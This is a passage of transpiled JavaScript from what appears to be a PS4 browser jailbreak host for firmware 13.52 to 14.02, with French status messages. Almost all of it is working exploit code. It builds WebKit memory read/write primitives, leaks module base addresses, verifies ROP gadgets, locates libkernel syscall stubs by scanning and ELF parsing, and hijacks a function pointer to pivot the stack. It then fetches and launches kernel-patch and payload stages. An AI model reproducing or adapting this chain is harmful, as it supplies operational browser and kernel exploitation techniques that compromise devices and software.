                for (var j = 0; j < 4; j++) for (var q = 0; q < plan.d[j]; q++) pos.push(j);
                for (var _j = 0; _j < pos.length; _j++) wnode(i++, base.add32(pos[_j]), DUM, false);
                return i;
              }, multiFire = function multiFire(jobs, label) {
                var need2 = 0;
                var _iterator10 = _createForOfIteratorHelper(jobs),
                  _step10;
                try {
                  for (_iterator10.s(); !(_step10 = _iterator10.n()).done;) {
                    var _j2 = _step10.value;
                    need2 += _j2.kind === "sweep" ? SWEEP * 2 : _j2.n;
                  }
                } catch (err) {
                  _iterator10.e(err);
                } finally {
                  _iterator10.f();
                }
                mark("MF-PLAN", label + " jobs=" + jobs.length + " nodes=" + need2 + " kinds=" + jobs.map(function (j) {
                  return j.kind;
                }).join(","));
                if (!check("mf-bounded-" + label, need2 > 0 && need2 <= MAXN, "need=" + need2 + " arena=" + MAXN)) return null;
                var nSink = jobs.reduce(function (a, j) {
                  return a + (j.kind === "sweep" ? SWEEP : j.kind === "oracle" ? 1 : 0);
                }, 0);
                var sAb = new ArrayBuffer(4 * Math.max(1, nSink));
                keepAlive2.push(sAb);
                var sDv = new DataView(sAb),
                  sAd = bufAddr(sAb);
                for (var k = 0; k < nSink; k++) sDv.setInt32(k * 4, 1073741824, true);
                var i = 0,
                  sk = 0;
                var base = [];
                var _iterator11 = _createForOfIteratorHelper(jobs),
                  _step11;
                try {
                  for (_iterator11.s(); !(_step11 = _iterator11.n()).done;) {
                    var _j3 = _step11.value;
                    base.push(sk);
                    if (_j3.kind === "sweep") {
                      for (var _k9 = 0; _k9 < SWEEP; _k9++) {
                        wnode(i++, _j3.step, DUM, false);
                        wnode(i++, _j3.probe, sAd.add32((sk + _k9) * 4), false);
                      }
                      sk += SWEEP;
                    } else if (_j3.kind === "oracle") {
                      for (var _k0 = 0; _k0 < _j3.n; _k0++) wnode(i++, _j3.addr, sAd.add32(sk * 4), false);
                      sk += 1;
                    } else {
                      for (var _k1 = 0; _k1 < _j3.n; _k1++) wnode(i++, _j3.addr, DUM, false);
                    }
                  }
                } catch (err) {
                  _iterator11.e(err);
                } finally {
                  _iterator11.f();
                }
                if (i === 0) return jobs.map(function () {
                  return null;
                });
                put(nodeDv, (i - 1) * NODE_SZ + 48, 0);
                if (runChain(i, label) === null) return null;
                if (!fireOk(label)) return null;
                var out = [];
                for (var q = 0; q < jobs.length; q++) {
                  var j = jobs[q];
                  if (j.kind === "sweep") {
                    var obs = "";
                    for (var _k8 = 0; _k8 < SWEEP; _k8++) obs += 1073741824 - sDv.getInt32((base[q] + _k8) * 4, true) > 0 ? "1" : "0";
                    out.push(decodeByte(obs, j.low));
                  } else if (j.kind === "oracle") {
                    var m = 1073741824 - sDv.getInt32(base[q] * 4, true);
                    out.push({
                      m: m,
                      v: m > 0 ? j.n - m + 1 : 0
                    });
                  } else out.push({
                    n: j.n
                  });
                }
                return out;
              }, kernFile = function kernFile(withBuf, tag) {
                olDv.setInt32(0, withBuf ? KF_BYTES : 0, true);
                olDv.setInt32(4, 0, true);
                var r = sc2(SYS.sysctl, mibAd, 2, withBuf ? kfAd : 0, olAd, 0, 0);
                var rv = r.i32,
                  er = rv < 0 ? errno() : 0;
                var ln = olDv.getUint32(0, true);
                mark("KF-SYSCTL", tag + " rv=" + rv + " errno=" + er + " oldlen=" + ln);
                return {
                  rv: rv,
                  err: er,
                  len: ln
                };
              }, planLow = function planLow(cur, tgt) {
                if (cur.hi >>> 0 !== tgt.hi >>> 0) return null;
                var b = [];
                for (var k = 0; k < 4; k++) b.push(cur.low >>> 8 * k & 255);
                b.push(0, 0, 0, 0);
                var t = [];
                for (var _k10 = 0; _k10 < 4; _k10++) t.push(tgt.low >>> 8 * _k10 & 255);
                function decwin(j) {
                  var c = -1;
                  for (var _k11 = 0; _k11 < 4 && j + _k11 < 8; _k11++) {
                    var v2 = b[j + _k11] + c;
                    if (v2 < 0) {
                      v2 += 256;
                      c = -1;
                    } else c = 0;
                    b[j + _k11] = v2;
                    if (c === 0) break;
                  }
                }
                var pos = [];
                for (var j = 0; j < 4; j++) {
                  var d = b[j] - t[j] & 255;
                  for (var q = 0; q < d; q++) {
                    pos.push(j);
                    decwin(j);
                  }
                }
                var lowOk = b[0] === t[0] && b[1] === t[1] && b[2] === t[2] && b[3] === t[3];
                var hiClean = b[4] === 0 && b[5] === 0 && b[6] === 0 && b[7] === 0;
                if (!lowOk || !hiClean || pos.length < 1 || pos.length > 4090) return null;
                return pos;
              };
              _offsetsFor = offsetsFor(navigator.userAgent), key = _offsetsFor.key, off = _offsetsFor.off;
              mark("BUILD", "jb=skipjb2 base=ef1670a");
              mark("FW", key || "(not a PS4 UA)");
              if (off) {
                _context0.n = 2;
                break;
              }
              try {
                document.body.classList.add("log");
              } catch (e) {}
              state("not a PS4 browser - debug mode", "warn");
              mark("NONPS4-DEBUG", "ua=" + (navigator.userAgent || "unknown"));
              try {
                mark("NONPS4-OFFSETS", "supported=" + Object.keys(PS4).join(","));
              } catch (e) {
                mark("NONPS4-OFFSETS", "error=" + String(e));
              }
              try {
                off14 = PS4["14.00"];
                if (off14) {
                  mark("NONPS4-14", "present webkit=" + off14.wk_expm1_builtin + " poprdi=0x" + off14.wk_POP_RDI_RET.toString(16) + " poprsi=0x" + off14.wk_POP_RSI_RET.toString(16) + " poprdx=0x" + off14.wk_POP_RDX_RET.toString(16));
                } else {
                  mark("NONPS4-14", "entry=missing");
                }
              } catch (e) {
                mark("NONPS4-14", "error=" + String(e));
              }
              try {
                info = globalThis.__CORE_MEM_INFO;
                if (info) {
                  mark("NONPS4-CORE", "hx1400=" + info.hx1400 + " memLevel=" + info.memLevel + " slots=" + info.slots + " drain=" + info.drainCount + " est=" + info.estimatedBytes);
                } else {
                  mark("NONPS4-CORE", "info=missing");
                }
              } catch (e) {
                mark("NONPS4-CORE", "error=" + String(e));
              }
              allDone = true;
              return _context0.a(2);
            case 2:
              fwKey = key || "unknown";
              __fbLastFw = fwKey;
              try {
                if (typeof window.__fbSetFw === "function") window.__fbSetFw(key || "");
              } catch (e) {}
              NO_PUBLIC_EXPLOIT = {
                "14.04": "FW 14.04 : aucun exploit public, ni userland ni noyau. Slopkit et Afterglow ont ete corriges dans cette revision. Aucune ecriture n'a ete faite sur la console. Source : consolemods.org/wiki/PS4:Exploit_Chart (rev. 99087)."
              };
              if (!(NO_PUBLIC_EXPLOIT[fwKey] && params.get("force") !== "1")) {
                _context0.n = 3;
                break;
              }
              state("firmware " + fwKey + " non supporte", "bad");
              setStatusText("Non pris en charge");
              mark("FIRMWARE", "UNSUPPORTED " + fwKey);
              notify("Firmware " + fwKey + " non supporte", NO_PUBLIC_EXPLOIT[fwKey], "bad", 15e3);
              mark("FIRMWARE", fwKey + " : " + NO_PUBLIC_EXPLOIT[fwKey]);
              mark("FIRMWARE", "supported=13.52,14.00,14.02");
              mark("FIRMWARE", "14.04 : rien a tenter, le host ne fera aucune ecriture");
              allDone = true;
              refused = true;
              finishUI(false, "refuse");
              return _context0.a(2);
            case 3:
              SUPPORTED_FW = {
                "13.52": 1,
                "14.00": 1,
                "14.02": 1
              };
              if (!(!SUPPORTED_FW[fwKey] && params.get("legacy") !== "1")) {
                _context0.n = 4;
                break;
              }
              isPs4 = /PlayStation\s*4/i.test(navigator.userAgent || "");
              why = isPs4 ? "Ce host ne livre la chaine complete que pour 13.52, 14.00 et 14.02. Aucune ecriture n'a ete faite sur la console." : "Navigateur non-PS4 detecte : rien a exploiter ici. Ouvre ce lien dans le navigateur de la PS4 (13.52 / 14.00 / 14.02).";
              state("firmware " + fwKey + " non pris en charge", "bad");
              setStatusText("Non pris en charge");
              mark("FIRMWARE", "NOT-SHIPPED " + fwKey);
              notify("Firmware " + fwKey + " non pris en charge", why, "bad", 12e3);
              mark("FIRMWARE", why);
              allDone = true;
              refused = true;
              finishUI(false, "refuse");
              return _context0.a(2);
            case 4:
              notify("PlayStation 4 d\xE9tect\xE9e", "Firmware " + fwKey + " \xB7 cha\xEEne Afterglow", "ok", 5e3);
              PRIMITIVE_ONLY = params.get("stop") === "primitive";
              if (!PRIMITIVE_ONLY) {
                _context0.n = 7;
                break;
              }
              state("testing WebKit primitive...", "warn");
              _context0.n = 5;
              return new Promise(function (resolve) {
                setTimeout(resolve, 0);
              });
            case 5:
              PRIMITIVE_LOUD2 = /FAIL|ERROR|THREW|RETRY|ABORT|PASS/i;
              _context0.n = 6;
              return establishPrimitive({
                maxAttempts: 3,
                onEvent: function onEvent(tag, detail, attempt2) {
                  var writer = PRIMITIVE_LOUD2.test(tag) ? mark : trace;
                  writer(tag, (attempt2 != null ? "[" + attempt2 + "] " : "") + (detail || ""));
                }
              });
            case 6:
              carrier3 = _context0.v;
              installWindowP(carrier3, {
                promote: false
              });
              pp = window.p;
              cell2 = pp.leakval(Math.expm1);
              nativeFn2 = pp.read8(pp.read8(cell2.add32(24)).add32(off.wk_JSFunction_m_function));
              webkitBase2 = nativeFn2.sub32(off.wk_expm1_builtin);
              aligned2 = function aligned2(value) {
                return value.hi > 0 && (value.low & 16383) === 0;
              };
              primitiveOk = aligned2(webkitBase2);
              try {
                errorFn2 = pp.read8(webkitBase2.add32(off.wk___imp___error));
                libkernelBase2 = errorFn2.sub32(off.k__error);
                mark("BASES", "webkit=" + webkitBase2 + " libkernel=" + libkernelBase2);
              } catch (baseError) {
                mark("BASES", "webkit=" + webkitBase2 + " libkernel=unresolved");
              }
              mark("PRIMITIVE-ONLY", primitiveOk ? "PASS" : "FAIL");
              allDone = true;
              finishUI(primitiveOk);
              return _context0.a(2);
            case 7:
              DO_JB = params.get("jb") !== "0";
              DO_PATCH = params.get("patch") !== "0";
              DO_PAYLOAD = params.get("payload") !== "0";
              SKIPJB = params.get("skipjb") !== "0";
              KEEP_JB = params.get("keepjb") === "1";
              FB1400_MODE = params.get("hx1400") === "1";
              AFTERGLOW_MODE = fwKey === "14.02" || fwKey === "14.00" || fwKey === "13.52" || params.get("afterglow") === "1";
              NEED_K = FB1400_MODE || AFTERGLOW_MODE ? [] : ["k_idt_rsvd", "k_oid_kern_file", "k_oid_maxfilesperproc", "k_oid_maxprocperuid", "k_oid_maxfiles", "k_arg1_maxfilesperproc", "k_arg1_maxprocperuid", "k_arg1_maxfiles", "k_prison0", "k_rootvnode"];
              missing = NEED_K.filter(function (k) {
                return off[k] === void 0;
              });
              if (check("kernel-table-present", missing.length === 0 || PROBE_MODE, "fw=" + fwKey + " missing=[" + missing.join(",") + "] -- dump this firmware with kdump5.html and derive its table with tools/kderive.py; stage=pre_primitive")) {
                _context0.n = 8;
                break;
              }
              return _context0.a(2);
            case 8:
              KPATCH_FILE = "patches/" + (off.kpatch || fwKey.replace(".", "") + ".bin");
              PAYLOAD_FILE = off.payload || "kylian.bin";
              __fbAgImport = null;
              __fbPayloadWarm = null;
              needPatch = FB1400_MODE || AFTERGLOW_MODE ? [] : ["k_sysent_661", "k_jmp_rsi"].filter(function (k) {
                return off[k] === void 0;
              });
              if (check("kpatch-table-present", !DO_PATCH || PROBE_MODE || needPatch.length === 0, "missing=[" + needPatch.join(",") + "] blob=" + KPATCH_FILE + " -- build it from patches/<fw>.c, see patches/1300.c")) {
                _context0.n = 9;
                break;
              }
              return _context0.a(2);
            case 9:
              needPl = FB1400_MODE || AFTERGLOW_MODE ? [] : ["wk___imp_pthread_create", "k_pthread_create"].filter(function (k) {
                return off[k] === void 0;
              });
              if (check("payload-table-present", !DO_PAYLOAD || PROBE_MODE || needPl.length === 0, "missing=[" + needPl.join(",") + "] payload=" + PAYLOAD_FILE)) {
                _context0.n = 10;
                break;
              }
              return _context0.a(2);
            case 10:
              mark("FW-STATUS", off.fw_status || "none");
              mark("FW-KTABLE", "idt_rsvd=" + (off.k_idt_rsvd === void 0 ? "undefined" : "0x" + off.k_idt_rsvd.toString(16)) + " prison0=" + (off.k_prison0 === void 0 ? "undefined" : "0x" + off.k_prison0.toString(16)) + " rootvnode=" + (off.k_rootvnode === void 0 ? "undefined" : "0x" + off.k_rootvnode.toString(16)) + " kpatch=" + KPATCH_FILE + " payload=" + PAYLOAD_FILE + " src=ps4_offsets.js");
              retryArg = parseInt(params.get("retry") || "", 10);
              RETRY_MAX = Number.isFinite(retryArg) && retryArg >= 0 ? retryArg : 1;
              RETRY_KEY = "jb1352-read-retry";
              retryCount = function retryCount() {
                try {
                  var v2 = parseInt(sessionStorage.getItem(RETRY_KEY) || "0", 10);
                  return Number.isFinite(v2) && v2 > 0 ? v2 : 0;
                } catch (e) {
                  return 0;
                }
              };
              clearRetry = function clearRetry() {
                try {
                  sessionStorage.removeItem(RETRY_KEY);
                } catch (e) {}
              };
              retryBenign = function retryBenign(why) {
                var n = retryCount();
                if (n >= RETRY_MAX) {
                  mark("AUTO-RELOAD-GIVEUP", "why=" + why + " reloads=" + n + " -- reboot and try again");
                  return false;
                }
                var stored = -1;
                try {
                  sessionStorage.setItem(RETRY_KEY, String(n + 1));
                  stored = parseInt(sessionStorage.getItem(RETRY_KEY) || "-1", 10);
                } catch (e) {
                  stored = -1;
                }
                if (stored !== n + 1) {
                  mark("AUTO-RELOAD-NO-STORAGE", "why=" + why + " wrote=" + (n + 1) + " read=" + stored);
                  return false;
                }
                mark("AUTO-RELOAD", "why=" + why + " reload=" + (n + 1) + "/" + RETRY_MAX);
                setTimeout(function () {
                  try {
                    if (typeof window.__fbSafeReload === "function") window.__fbSafeReload("read-retry");else location.reload();
                  } catch (e) {}
                }, 400);
                return true;
              };
              if (retryCount() > 0) mark("AUTO-RELOAD-RESUME", "reload=" + retryCount() + "/" + RETRY_MAX);
              state("running the primitive...", "warn");
              _context0.n = 11;
              return new Promise(function (r) {
                return setTimeout(r, 0);
              });
            case 11:
              PRIMITIVE_LOUD = /FAIL|ERROR|THREW|RETRY|ABORT|PASS/i;
              entryEvents = [];
              entryCount = 0;
              _context0.p = 12;
              _context0.n = 13;
              return establishPrimitive({
                maxAttempts: 3,
                onEvent: function onEvent(t, d, a) {
                  entryCount++;
                  entryEvents.push(t + (a == null ? "" : "[" + a + "]"));
                  if (entryEvents.length > 8) entryEvents.shift();
                  (PRIMITIVE_LOUD.test(t) ? mark : trace)(t, (a != null ? "[" + a + "] " : "") + (d || ""));
                }
              });
            case 13:
              carrier2 = _context0.v;
            case 14:
              _context0.p = 14;
              primitiveReady = true;
              mark("CORE-ENTRY-SUMMARY", "events=" + entryCount + " last=" + entryEvents.join(","));
              return _context0.f(14);
            case 15:
              installWindowP(carrier2, {
                promote: false
              });
              if (window.p) {
                _context0.n = 16;
                break;
              }
              throw new Error("window.p was not installed");
            case 16:
              p = window.p;
              mark("PAIR-STATUS", "state=" + pairStatus.state + " promoted=" + pairStatus.promoted + "   (promotion off: the 137 MB stays pinned)");
              mark("PRIMITIVE-OK", "");
              cell = p.leakval(Math.expm1);
              nativeFn = p.read8(p.read8(cell.add32(24)).add32(off.wk_JSFunction_m_function));
              webkitBase = nativeFn.sub32(off.wk_expm1_builtin);
              errorFn = p.read8(webkitBase.add32(off.wk___imp___error));
              libkernelBase = errorFn.sub32(off.k__error);
              if (FB1400_MODE || AFTERGLOW_MODE || PROBE_MODE) {
                libkernelAdjust = libkernelBase.low & 16383;
                if (libkernelAdjust !== 0) {
                  libkernelBase = libkernelBase.sub32(libkernelAdjust);
                  mark("FB1400-LIBKERNEL-ALIGN", "adjust=0x" + libkernelAdjust.toString(16) + " base=" + libkernelBase);
                }
              }
              mark("BASES", "webkit=" + webkitBase + " libkernel=" + libkernelBase);
              aligned = function aligned(v2) {
                return v2.hi > 0 && (v2.low & 16383) === 0;
              };
              if (check("module-bases-0x4000-aligned", aligned(webkitBase) && aligned(libkernelBase), "")) {
                _context0.n = 17;
                break;
              }
              return _context0.a(2);
            case 17:
              G = {};
              GAD = [["POP_RDI_RET", off.wk_POP_RDI_RET, [95, 195]], ["POP_RSI_RET", off.wk_POP_RSI_RET, [94, 195]], ["POP_RDX_RET", off.wk_POP_RDX_RET, [90, 195]], ["POP_RCX_RET", off.wk_POP_RCX_RET, [89, 195]], ["POP_R8_RET", off.wk_POP_R8_RET, [null, 88, 195]], ["POP_R9_RET", off.wk_POP_R9_RET, [null, 89, 195]], ["POP_RAX_RET", off.wk_POP_RAX_RET, [88, 195]], ["LEAVE_RET", off.wk_LEAVE_RET, [201, 195]], ["MOV_RDI_RAX_RET", off.wk_MOV_QWORD_PTR_RDI_RAX_RET, [72, 137, 7, 195]], ["G0", off.wk_MOV_RDI_RSI_30_CALL, [72, 139, 126, 48]], ["G1", off.wk_POP_RAX_MOV_RAX_JMP_18, [88, 72, 139, 7]], ["G2", off.wk_PUSH_RBP_MOV_RBP_RSP_10, [85, 72, 137, 229]], ["G3", off.wk_MOV_RDI_RAX_8_CALL_20, [72, 139, 120, 8]], ["G4", off.wk_MOV_RDX_RAX_18_CALL_10, [72, 139, 80, off.pivot_view_sp]], ["G5", off.wk_PUSH_RDX_POP_RSP_RET, [82, 92, 195]]];
              gated = 0;
              _i43 = 0, _GAD = GAD;
            case 18:
              if (!(_i43 < _GAD.length)) {
                _context0.n = 24;
                break;
              }
              _GAD$_i = _slicedToArray(_GAD[_i43], 3), nm = _GAD$_i[0], rva = _GAD$_i[1], pat = _GAD$_i[2];
              a = webkitBase.add32(rva);
              good = true;
              i = 0;
            case 19:
              if (!(i < pat.length)) {
                _context0.n = 22;
                break;
              }
              if (!(pat[i] === null)) {
                _context0.n = 20;
                break;
              }
              return _context0.a(3, 21);
            case 20:
              if (!(p.read1(a.add32(i)) !== pat[i])) {
                _context0.n = 21;
                break;
              }
              good = false;
              return _context0.a(3, 22);
            case 21:
              ++i;
              _context0.n = 19;
              break;
            case 22:
              if (good) {
                G[nm] = a;
                gated++;
              } else mark("GADGET-BAD", nm);
            case 23:
              _i43++;
              _context0.n = 18;
              break;
            case 24:
              if (check("gadget-table-fits-module", gated === GAD.length, gated + "/" + GAD.length)) {
                _context0.n = 25;
                break;
              }
              return _context0.a(2);
            case 25:
              argGadget = [G.POP_RDI_RET, G.POP_RSI_RET, G.POP_RDX_RET, G.POP_RCX_RET, G.POP_R8_RET, G.POP_R9_RET];
              stubAddr = new Map();
              seeded = 0;
              if (!off.k_stubs) {
                _context0.n = 29;
                break;
              }
              _t13 = _regeneratorKeys(off.k_stubs);
            case 26:
              if ((_t14 = _t13()).done) {
                _context0.n = 29;
                break;
              }
              numStr = _t14.value;
              num3 = +numStr, o = off.k_stubs[numStr];
              v2 = p.read8(libkernelBase.add32(o));
              if (!((v2.low & 16777215) !== 12633928 || v2.hi >>> 24 !== 73)) {
                _context0.n = 27;
                break;
              }
              return _context0.a(3, 26);
            case 27:
              if (!((v2.low >>> 24 | (v2.hi & 16777215) << 8) >>> 0 !== num3)) {
                _context0.n = 28;
                break;
              }
              return _context0.a(3, 26);
            case 28:
              stubAddr.set(num3, libkernelBase.add32(o));
              seeded++;
              _context0.n = 26;
              break;
            case 29:
              need = new Set(Object.keys(SYS).map(function (k) {
                return SYS[k];
              }).filter(function (n) {
                return !stubAddr.has(n);
              }));
              scanned = 0;
              _o = 0;
            case 30:
              if (!(_o < off.k_scan_stage1 && need.size)) {
                _context0.n = 34;
                break;
              }
              _v = p.read8(libkernelBase.add32(_o));
              if (!((_v.low & 16777215) !== 12633928 || _v.hi >>> 24 !== 73)) {
                _context0.n = 31;
                break;
              }
              return _context0.a(3, 33);
            case 31:
              _num = (_v.low >>> 24 | (_v.hi & 16777215) << 8) >>> 0;
              if (need.has(_num)) {
                _context0.n = 32;
                break;
              }
              return _context0.a(3, 33);
            case 32:
              stubAddr.set(_num, libkernelBase.add32(_o));
              need.delete(_num);
              scanned++;
            case 33:
              _o += 16;
              _context0.n = 30;
              break;
            case 34:
              mark("STUBS", "seeded=" + seeded + " scanned=" + scanned);
              miss = Object.keys(SYS).filter(function (k) {
                return !stubAddr.has(SYS[k]);
              });
              if (check("syscall-page-needs-stub", miss.length === 0, miss.join(","))) {
                _context0.n = 35;
                break;
              }
              return _context0.a(2);
            case 35:
              if (!PROBE_MODE) {
                _context0.n = 46;
                break;
              }
              rd42 = function rd42(a) {
                return p.read4(a) >>> 0;
              };
              B2 = libkernelBase;
              symHash = function symHash(name) {
                var h = 0;
                for (var _i44 = 0; _i44 < name.length; _i44++) h = (h << 4) + name.charCodeAt(_i44);
                var g2 = h & 4026531840;
                if (g2) h ^= g2 >>> 24;
                return (h & ~g2) >>> 0;
              };
              cstrAt = function cstrAt(addr) {
                var out = "";
                for (var _i45 = 0; _i45 < 64; _i45++) {
                  var b = p.read1(addr.add32(_i45));
                  if (b === 0) break;
                  out += String.fromCharCode(b);
                }
                return out;
              };
              phoff = p.read8(B2.add32(32));
              phentsize = rd42(B2.add32(54)) & 65535;
              phnum = rd42(B2.add32(56)) & 65535;
              dynV = null;
              k = 0;
            case 36:
              if (!(k < phnum)) {
                _context0.n = 38;
                break;
              }
              ph = B2.add32(phoff).add32(k * phentsize);
              if (!(rd42(ph) === 2)) {
                _context0.n = 37;
                break;
              }
              dynV = p.read8(ph.add32(16));
              return _context0.a(3, 38);
            case 37:
              k++;
              _context0.n = 36;
              break;
            case 38:
              strV = null, symV = null, hashV = null, symEnt = 24;
              if (!dynV) {
                _context0.n = 42;
                break;
              }
              _k12 = 0;
            case 39:
              if (!(_k12 < 4096)) {
                _context0.n = 42;
                break;
              }
              tag = p.read8(dynV.add32(_k12 * 16));
              val = p.read8(dynV.add32(_k12 * 16 + 8));
              if (!(tag.low === 0 && tag.hi === 0)) {
                _context0.n = 40;
                break;
              }
              return _context0.a(3, 42);
            case 40:
              if (tag.low === 5) strV = val;else if (tag.low === 6) symV = val;else if (tag.low === 4) hashV = val;else if (tag.low === 11) symEnt = val.low >>> 0;
            case 41:
              _k12++;
              _context0.n = 39;
              break;
            case 42:
              check("elf-dynamic-parsed", !!dynV && !!strV && !!symV && !!hashV, "dyn=" + dynV + " strtab=" + strV + " symtab=" + symV + " hash=" + hashV);
              mountStub = null, mountNum = -1;
              if (!(dynV && strV && symV && hashV)) {
                _context0.n = 45;
                break;
              }
              nbucket = rd42(B2.add32(hashV));
              h = symHash("mount");
              idx = rd42(B2.add32(hashV).add32(8 + h % nbucket * 4));
              guard = 0;
            case 43:
              if (!(idx !== 0 && guard++ < 4096)) {
                _context0.n = 45;
                break;
              }
              sym = B2.add32(symV).add32(idx * symEnt);
              if (!(cstrAt(B2.add32(strV).add32(rd42(sym))) === "mount")) {
                _context0.n = 44;
                break;
              }
              mountStub = B2.add32(p.read8(sym.add32(8)));
              sv = p.read8(mountStub);
              if ((sv.low & 16777215) === 12633928 && sv.hi >>> 24 === 73) mountNum = (sv.low >>> 24 | (sv.hi & 16777215) << 8) >>> 0;
              return _context0.a(3, 45);
            case 44:
              idx = rd42(B2.add32(hashV).add32(8 + nbucket * 4 + idx * 4));
              _context0.n = 43;
              break;
            case 45:
              check("mount-sym-found", !!mountStub, mountStub ? "stub=" + mountStub + " syscall=" + mountNum : "mount NOT exported by libkernel .dynsym");
              if (mountStub && mountNum >= 0) {
                strBuf = function strBuf(txt) {
                  var ab = new ArrayBuffer(txt.length + 1);
                  keepAlive2.push(ab);
                  var u8 = new Uint8Array(ab);
                  for (var _i46 = 0; _i46 < txt.length; _i46++) u8[_i46] = txt.charCodeAt(_i46);
                  u8[txt.length] = 0;
                  return ab;
                };
                typeAb = strBuf("ufs");
                dirAb = strBuf("/mnt/usb0");
                specAb = strBuf("/dev/da0s1");
                argsAb = new ArrayBuffer(32);
                keepAlive2.push(argsAb);
                put(new DataView(argsAb), 0, bufAddr(specAb));
                mrv = callAddr(mountStub, [bufAddr(typeAb), bufAddr(dirAb), 1, bufAddr(argsAb)]).i32;
                merr = mrv !== 0 ? errno() : 0;
                mark("PROBE-MOUNT", "mount(syscall=" + mountNum + ",ufs,/mnt/usb0,RDONLY,/dev/da0s1) rv=" + mrv + " errno=" + merr + " (2=ENOENT-no-usb 1=EPERM-sandbox 0=mounted?!)");
              }
              mark("PROBE-DONE", "mount reachability probed; stopping");
              return _context0.a(2);
            case 46:
              PB_SIZE = Math.max(40, off.pivot_view_sp + 8 + 15 & ~15);
              M = makeCtx();
              mainMf = p.read8(cell.add32(24)).add32(off.wk_JSFunction_m_function);
              mainOrig = p.read8(mainMf);
              pivotObj = {};
              keepAlive2.push(pivotObj);
              pivotCell = p.leakval(pivotObj);
              p.write8(mainMf, G.G0);
              mainArmed = true;
              sc2 = function sc2(num3) {
                for (var _len2 = arguments.length, a = new Array(_len2 > 1 ? _len2 - 1 : 0), _key2 = 1; _key2 < _len2; _key2++) {
                  a[_key2 - 1] = arguments[_key2];
                }
                return callAddr(stubAddr.get(num3), a);
              };
              closeFd = function closeFd(fd) {
                return sc2(SYS.close, fd).i32;
              };
              restartAdvised = false;
              if (!(params.get("mini_only") === "1")) {
                _context0.n = 51;
                break;
              }
              _context0.p = 47;
              _context0.n = 48;
              return Promise.resolve().then(function () {
                return init_fb_kevent(), fb_kevent_exports;
              });
            case 48:
              mini = _context0.v;
              _context0.n = 49;
              return mini.runMini({
                p: p,
                sc: sc2,
                callAddr: callAddr,
                bufAddr: bufAddr,
                errno: errno,
                webkitBase: webkitBase,
                libkernelBase: libkernelBase,
                G: G,
                stubAddr: stubAddr,
                int64: int64,
                params: params,
                keepAlive: keepAlive2,
                mark: mark,
                markSync: markSync,
                trace: trace,
                state: state,
                check: check,
                fetchFile: function () {
                  var _fetchFile = _asyncToGenerator(_regenerator().m(function _callee(path) {
                    var response, _t, _t2;
                    return _regenerator().w(function (_context) {
                      while (1) switch (_context.n) {
                        case 0:
                          _context.n = 1;
                          return fetch(path);
                        case 1:
                          response = _context.v;
                          if (response.ok) {
                            _context.n = 2;
                            break;
                          }
                          throw new Error(path + " HTTP " + response.status);
                        case 2:
                          _t = Uint8Array;
                          _context.n = 3;
                          return response.arrayBuffer();
                        case 3:
                          _t2 = _context.v;
                          return _context.a(2, new _t(_t2));
                      }
                    }, _callee);
                  }));
                  function fetchFile(_x21) {
                    return _fetchFile.apply(this, arguments);
                  }
                  return fetchFile;
                }()
              });
            case 49:
              ok = _context0.v;
              mark("MINI-FINAL", "executed_and_readback=" + ok);
              allDone = true;
              finishUI(ok === true);
              return _context0.a(2);
            case 50:
              _context0.p = 50;
              _t15 = _context0.v;
              mark("MINI-ERROR", String(_t15));
              allDone = true;
              finishUI(false);
              return _context0.a(2);
            case 51:
              if (!AFTERGLOW_MODE) {
                _context0.n = 70;
                break;
              }
              try {
                if (sessionStorage.getItem("fb_jb_done") === "1") {
                  mark("AFTERGLOW-SKIP", "session flag ignored -- kernel state is re-verified by the chain");
                }
              } catch (e) {}
              _context0.p = 52;
              need2 = [PAYLOAD_FILE, "patchset-" + fwKey.replace(".", "") + ".bin"];
              missing2 = [];
              _i47 = 0;
            case 53:
              if (!(_i47 < need2.length)) {
                _context0.n = 59;
                break;
              }
              f = need2[_i47];
              okFile = false;
              _context0.p = 54;
              _context0.n = 55;
              return fetch("./" + f + "?_pre=" + Date.now(), {
                cache: "no-store"
              });
            case 55:
              r = _context0.v;
              okFile = !!(r && r.ok);
              _context0.n = 57;
              break;
            case 56:
              _context0.p = 56;
              _t16 = _context0.v;
              okFile = false;
            case 57:
              if (!okFile) missing2.push(f);
              mark("PREFLIGHT", f + (okFile ? " ok" : " ABSENT"));
            case 58:
              _i47++;
              _context0.n = 53;
              break;
            case 59:
              if (!missing2.length) {
                _context0.n = 60;
                break;
              }
              msg2 = "Fichier(s) manquant(s) sur le host : " + missing2.join(", ") + ". Rien n'a ete tente sur la console.";
              state("fichiers manquants", "bad");
              mark("PREFLIGHT-FAIL", msg2);
              notify("Fichiers manquants", msg2, "bad", 15e3);
              allDone = true;
              refused = true;
              finishUI(false, "refuse");
              return _context0.a(2);
            case 60:
              _context0.n = 62;
              break;
            case 61:
              _context0.p = 61;
              _t17 = _context0.v;
              mark("PREFLIGHT", "controle impossible: " + (_t17 && _t17.message));
            case 62:
              mark("AFTERGLOW", "fw=" + fwKey + " payload=" + PAYLOAD_FILE);
              notify("Noyau " + fwKey, "\xC9tape noyau Afterglow lanc\xE9e (WebKit + kernel).", "ok", 6e3);
              state("afterglow (" + fwKey + ")...", "warn");
              try {
                if (typeof window.__fbStartElapsed === "function") window.__fbStartElapsed();
              } catch (eT) {}
              try {
                sessionStorage.setItem("payload_path", PAYLOAD_FILE);
              } catch (e) {}
              if (!params.has("payload")) params.set("payload", PAYLOAD_FILE);
              if (!params.has("mode")) params.set("mode", "goldhen");
              agOk = false, agRan = false;
              _context0.p = 63;
              _context0.n = 64;
              return Promise.resolve().then(function () {
                return init_afterglow(), afterglow_exports;
              });
            case 64:
              ag = _context0.v;
              agCtx = {
                p: p,
                callAddr: callAddr,
                bufAddr: bufAddr,
                errno: errno,
                params: params,
                keepAlive: keepAlive2,
                mark: mark,
                state: state,
                libkernelBase: libkernelBase,
                webkitBase: webkitBase,
                stubAddr: stubAddr,
                off: off,
                fw: fwKey
              };
              if (!(params.get("afterglow") === "probe")) {
                _context0.n = 65;
                break;
              }
              probed = ag.probeAfterglow(agCtx);
              agOk = !!(probed && probed.ok);
              mark("AFTERGLOW-PROBE", agOk ? "ok" : JSON.stringify(probed && probed.reasons));
              _context0.n = 67;
              break;
            case 65:
              agRan = true;
              try {
                window.__fbWarmPayload = null;
              } catch (e) {}
              _context0.n = 66;
              return ag.runAfterglow(agCtx);
            case 66:
              agOk = !!_context0.v;
            case 67:
              _context0.n = 69;
              break;
            case 68:
              _context0.p = 68;
              _t18 = _context0.v;
              mark("AG-FAIL", _t18 && _t18.message ? _t18.message : String(_t18));
            case 69:
              try {
                if (agOk) {
                  try {
                    sessionStorage.setItem("fb_jb_done", "1");
                  } catch (e) {}
                  try {
